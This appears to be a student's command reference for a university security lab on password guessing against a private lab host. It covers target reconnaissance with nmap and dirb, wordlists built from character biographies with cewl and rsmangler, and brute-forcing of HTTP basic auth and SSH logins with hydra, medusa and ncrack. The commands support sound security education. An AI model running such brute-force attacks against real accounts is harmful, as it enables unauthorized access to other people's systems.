# Lab 5.1 - Password Guessing Commands Reference

## Target Information
- **Target IP:** 10.0.5.21
- **DNS Server:** shire (10.0.5.22)

---

## Deliverable 1: NSLookup

```bash
nslookup 10.0.5.21 10.0.5.22
```

---

## Building Wordlists

### Step 1: Use CEWL to Create Initial Wordlists

```bash
# Create wordlists for each character
cewl http://10.0.5.21/bios/frodo -d 2 -m 5 -w frodo_wordlist.txt
cewl http://10.0.5.21/bios/pippin -d 2 -m 5 -w pippin_wordlist.txt
cewl http://10.0.5.21/bios/bilbo -d 2 -m 5 -w bilbo_wordlist.txt
cewl http://10.0.5.21/bios/samwise -d 2 -m 5 -w samwise_wordlist.txt
```

### Step 2: View and Clean Wordlists

```bash
# View the wordlists
cat frodo_wordlist.txt
cat pippin_wordlist.txt
cat bilbo_wordlist.txt
cat samwise_wordlist.txt

# Count words in each list
wc -l *_wordlist.txt
```

### Step 3: Create Short Lists (4-5 unique proper nouns each)

```bash
# Create short lists with your best 4-5 words per character
nano bilbo_short.txt
nano frodo_short.txt
nano pippin_short.txt
nano samwise_short.txt
```

**Remember:** Add a blank line at the end of each short list file!

### Step 4: Mangle Wordlists with rsmangler

```bash
# Mangle each short list (min 9, max 12 characters)
rsmangler --file bilbo_short.txt --output bilbo_mangled.txt --min 9 --max 12
rsmangler --file frodo_short.txt --output frodo_mangled.txt --min 9 --max 12
rsmangler --file pippin_short.txt --output pippin_mangled.txt --min 9 --max 12
rsmangler --file samwise_short.txt --output samwise_mangled.txt --min 9 --max 12

# Check the size of mangled lists (should be under 1,500 lines each)
wc -l *_mangled.txt
```

---

## Deliverable 2: Service Scan

```bash
# Scan for listening TCP services with version detection
nmap -sV 10.0.5.21
```

---

## Deliverable 3: Directory Enumeration with dirb

```bash
# Run dirb with recursion turned off (-r flag)
dirb http://10.0.5.21 -r
```

---

## Deliverable 4: Access Protected Directory

```bash
# Try to access the protected directory (replace /secret/ with actual path found)
curl http://10.0.5.21/secret/

# Or visit in browser:
# http://10.0.5.21/secret/
```

---

## Deliverable 5: HTTP Password Cracking (3 out of 4)

**Usernames:** frodo, bilbo, pippin, samwise

**CRITICAL:** Always end the directory path with a `/` to avoid false positives!

```bash
# Crack HTTP basic auth passwords for each user
hydra -l frodo -P frodo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /secret/
hydra -l pippin -P pippin_mangled.txt 10.0.5.21 http-get /secret/
hydra -l samwise -P samwise_mangled.txt 10.0.5.21 http-get /secret/
```

### Verify in Browser

```bash
# Test each discovered password in browser:
# http://10.0.5.21/secret/
```

---

## Deliverable 6: SSH Password Cracking (3 out of 4)

**SSH Usernames (format: first.lastname):**
- frodo.baggins
- bilbo.baggins
- samwise.gamgee
- peregrin.took (NOT pippin - that's a nickname!)

```bash
# Crack SSH passwords for each user
hydra -l frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21
hydra -l bilbo.baggins -P bilbo_mangled.txt ssh://10.0.5.21
hydra -l samwise.gamgee -P samwise_mangled.txt ssh://10.0.5.21
hydra -l peregrin.took -P pippin_mangled.txt ssh://10.0.5.21
```

### Test SSH Login

```bash
# Test discovered credentials
ssh frodo.baggins@10.0.5.21
ssh bilbo.baggins@10.0.5.21
ssh samwise.gamgee@10.0.5.21
ssh peregrin.took@10.0.5.21
```

---

## Alternative Tools (Optional)

### Using Medusa Instead of Hydra

```bash
# HTTP basic auth
medusa -h 10.0.5.21 -u frodo -P frodo_mangled.txt -M http -m DIR:/secret/

# SSH
medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh
```

### Using ncrack Instead of Hydra

```bash
# HTTP basic auth
ncrack -u frodo -P frodo_mangled.txt http://10.0.5.21/secret/

# SSH
ncrack -u frodo.baggins -P frodo_mangled.txt ssh://10.0.5.21
```

---

## Useful Commands

### File Management

```bash
# Create directory
mkdir wordlists

# Move files
mv *_wordlist.txt wordlists/

# Copy files
cp -r wordlists/ ~/SEC-335-215/

# View file contents
cat filename.txt
head -20 filename.txt
tail -20 filename.txt

# Count lines in file
wc -l filename.txt
```

### Git Commands

```bash
# Navigate to repo
cd ~/SEC-335-215

# Add files
git add .

# Commit changes
git commit -m "Your commit message"

# Push to GitHub
git push origin main

# Pull changes
git pull origin main
```

---

## Tips and Notes

1. **CEWL Issues:** If cewl returns few words, adjust the `-d` (depth) flag
2. **Rsmangler:** Make sure short list files have a blank line at the end
3. **Hydra False Positives:** Always end HTTP directory paths with `/`
4. **Verify Passwords:** Test all discovered passwords in a browser or SSH client
5. **SSH Username Format:** Use `first.lastname` not just first name
6. **Pippin's SSH:** Username is `peregrin.took` (his real name, not nickname)

---

## Recommended Word Selection (Proper Nouns)

### Bilbo
- Belladonna (mother)
- Bungo (father)
- Baggins (family)
- Hobbiton (home)
- Sting (sword)

### Frodo
- Drogo (father)
- Primula (mother)
- Brandybuck (family)
- Strider (friend)
- Burden (ring theme)

### Pippin
- Paladin (father)
- Eglantine (mother)
- Tuckborough (home)
- Faramir (friend)
- Diamond (spouse)

### Samwise
- Hamfast (father)
- Rosie (spouse)
- Gamgee (family)
- Gardener (profession)
- Elanor (daughter)

---

## Deliverable 7: Journal Entry

Create a wiki page documenting:
- Notes on using CEWL
- Notes on using rsmangler with parameters
- Any issues encountered and how they were resolved
- Notes on hydra/medusa/ncrack usage
- Successfully cracked credentials (save for later use!)

---

## Deliverable 8: Reflection Questions

Answer these questions:
1. Are your own passwords guessable?
2. Are they repeated over multiple systems and services?
3. Are they included in lists such as rockyou?
4. How can you improve your password tradecraft?
5. What are you doing right?